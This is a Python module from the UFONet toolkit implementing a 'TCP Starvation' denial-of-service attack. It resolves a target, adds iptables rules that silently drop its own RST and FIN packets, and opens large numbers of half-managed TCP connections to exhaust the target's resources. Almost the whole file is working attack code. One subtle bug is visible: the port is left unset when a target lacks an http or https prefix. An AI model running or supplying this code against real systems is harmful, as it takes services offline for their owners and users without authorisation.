#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, socket, select, os, time, re, subprocess
from urllib.parse import urlparse

# UFONet TCP Starvation (NUKE)
def connect(ip, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setblocking(0)
    s.connect_ex((ip, port))
    return s

def nukeize(ip, port, rounds):
    n=0
    # M5: a target with shell metacharacters must never reach a command line
    if not re.match(r"^[A-Za-z0-9._-]+$", str(ip)) or not (1 <= int(port) <= 65535):
        print("[Error] [AI] [NUKE] Refusing an unsafe target/port -> [Aborting!]")
        return
    try: # RFC793 will lacks an exception if reset is not sent
        if sys.platform.startswith("linux"):
            import resource
            try:
                resource.setrlimit(resource.RLIMIT_NOFILE, (100000, 100000)) # modify kernel ulimit to: 100000
            except (ValueError, OSError):
                pass
            # M5: argv list (no shell), and the ip/port are validated so a
            # target carrying metacharacters cannot reach a command line
            _rules = [["iptables", "-A", "OUTPUT", "-d", str(ip), "-p", "tcp",
                       "--dport", str(int(port)), "--tcp-flags", "RST", "RST", "-j", "DROP"],
                      ["iptables", "-A", "OUTPUT", "-d", str(ip), "-p", "tcp",
                       "--dport", str(int(port)), "--tcp-flags", "FIN", "FIN", "-j", "DROP"]]
            for _rule in _rules:
                subprocess.run(_rule, check=False)
            epoll = select.epoll()
        else:
            epoll = None
            _rules = []
        connections = {}
        try:
            for x in range (0,int(rounds)):
                try:
                    n=n+1
                    s = connect(ip, port)
                    print("[Info] [AI] [NUKE] Firing 'nuke' ["+str(n)+"] -> [SHOCKING!]")
                    connections[s.fileno()] = s
                    if epoll:
                        epoll.register(s.fileno(), select.EPOLLOUT|select.EPOLLONESHOT)
                except Exception:
                    print("[Error] [AI] [NUKE] Failed to engage with 'nuke' ["+str(n)+"]")
        finally:
            if sys.platform.startswith("linux"):
                for _rule in _rules: # restore IPTABLES (remove what we added)
                    _remove = list(_rule)
                    _remove[2] = "-D"
                    subprocess.run(_remove, check=False)
    except Exception:
        print("[Error] [AI] [NUKE] Failing to engage... -> Is still target online? -> [Checking!]")

class NUKE(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] TCP Starvation (NUKE) is ready to fire: [" , rounds, "nukes ]")
        if target.startswith('http://'):
            target = target.replace('http://','')
            port = 80
        elif target.startswith('https://'):
            target = target.replace('https://','')
            port = 443
        try:
            ip = socket.gethostbyname(target)
        except (OSError, socket.error):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:  # was: bare except
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [NUKE] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        nukeize(ip, port, rounds) # attack with NUKE using threading
